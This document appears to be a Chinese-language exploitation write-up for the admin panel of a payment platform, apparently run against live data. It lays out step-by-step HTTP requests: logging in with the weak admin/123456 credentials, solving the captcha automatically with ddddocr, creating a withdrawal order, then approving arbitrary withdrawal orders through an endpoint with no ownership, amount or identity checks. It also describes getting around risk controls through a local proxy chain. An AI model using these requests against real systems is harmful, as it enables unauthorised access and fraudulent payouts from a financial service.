# admin Finance/cashlog_check 任意提现单审批通过（无归属/金额/身份前置校验）

## 前置条件
1. admin 后台 token：POST /ht.php?c=Login&a=loginAct（acname=admin&pwd=md5(123456)&code=ddddocr 识别 4 位验证码）——admin/123456 弱凭据可再生 token；盘上长效 token 亦有效。
2. 一张已落库的待审核提现单（cashlog 行）。生成方式：任一码商会话下 POST /ht.php?c=Finance&a=balance_cash（blog_id=绑卡id&money=金额&password2=md5(二级密码)），余额会被真实扣减（含手续费 3%）。

## 复现步骤
1. 列表确认待审核行：
```
POST /ht.php?c=Finance&a=cashlog_list
body: token=<admin_token>&page=1&limit=50
```
判据：200 返回 {"code":"1","data":{"list":[{"id":"2","uid":"1027","money":"100.00","status_flag":"待审核",...}]}}，含 bank_account/bank_realname 收款信息。

2. 单参数推送状态为已通过：
```
POST /ht.php?c=Finance&a=cashlog_check
body: token=<admin_token>&item_id=<提现单id>&status=2&remark=<标记备注>
```
判据：200 {"code":"1","msg":"操作成功","data":{"check_time":"...","csn":"control channel..."}}。status=2 即【已通过】；无任何归属/金额/身份校验，任意 item_id 均可推。

3. 回读持久化：
```
POST /ht.php?c=Finance&a=cashlog_list  (token/page/limit)
```
判据：目标行 status=2、status_flag=已通过、check_time 落库、remark=自定义备注。

## 效果边界
- 本接口只推「审核通过」状态；「待支付→打款」需再走 c=Finance&a=cashlog_bkcf 拨款动作。
- 改前务必先 cashlog_list 落盘备份原行（改线上数据合规要求）。

## 失败常见原因
- token 失效：重新走 loginAct + ddddocr 取新 token。
- item_id 填错/单已非待审核：先列表核对当前 status_flag。
- 代理出口被风控：走本机代理链（本例经 127.0.0.1:7890）重试。